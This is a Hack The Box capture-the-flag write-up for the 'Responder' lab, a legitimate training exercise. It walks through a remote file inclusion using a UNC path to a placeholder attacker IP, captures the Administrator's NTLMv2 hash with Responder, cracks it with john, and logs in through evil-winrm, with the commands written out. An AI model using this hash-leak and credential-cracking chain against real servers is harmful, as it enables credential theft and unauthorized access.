# Responder

## Room info
Platform: Hack The Box, Starting Point.
Tier: 1.
Category: Web (RFI) + Windows (NTLM).
Difficulty: Very Easy.

## Summary
This box runs a Windows web server with a page parameter that is vulnerable to remote file inclusion over a UNC path. I used this to leak the Administrator's NTLM hash to Responder, cracked the hash offline, and logged in with WinRM to read the flag.

## Reconnaissance
An nmap scan showed two open ports:
- 80/tcp, Apache (running on XAMPP for Windows)
- 5985/tcp, WinRM

The site redirected to `unika.htb`, so I added this hostname to `/etc/hosts`.

## Enumeration
The site used a `page` parameter to load language files through PHP. I tested it with a UNC path:
```
http://unika.htb/index.php?page=//<ATTACKER_IP>/test
```
The response showed a PHP warning that the server tried to open a UNC path directly, which confirmed that the `page` parameter was vulnerable to remote file inclusion (RFI).

## Exploitation
I started Responder to listen for incoming authentication requests:
```
sudo responder -I tun0
```
I then triggered the UNC path again through the `page` parameter, pointing it at my attacker machine. The Windows server tried to authenticate to my fake share and sent the Administrator's NTLMv2 hash to Responder.

I saved the captured hash from `/usr/share/responder/logs/` and cracked it offline:
```
john --wordlist=rockyou.txt hash.txt
```
With the cracked password, I connected to the target using evil-winrm:
```
evil-winrm -i <TARGET_IP> -u Administrator -p <password>
```
I read the flag from `C:\Users\mike\Desktop\flag.txt`.

## Privilege Escalation
Not needed. The cracked account was already Administrator.

## Problems I Ran Into
No hash arrived at first. I checked with tcpdump and saw ICMP "admin prohibited" replies, which meant my local firewalld was blocking ports 139 and 445. Stopping firewalld fixed this.

Later, evil-winrm and pywinrm timed out even though `curl` to port 5985 returned a 405 response. This was caused by the VPN tunnel MTU being too high. Lowering it fixed the connection:
```
sudo ip link set dev tun0 mtu 1200
```

## What I Learned
A PHP `include()` call that accepts a UNC path on Windows can leak NTLM hashes to an attacker-controlled listener. NTLMv2 hashes can often be cracked offline when the password is weak. When a lab connection partially works, it is worth checking both the local firewall and the VPN tunnel MTU.

## Flag
Found and submitted on HTB platform.
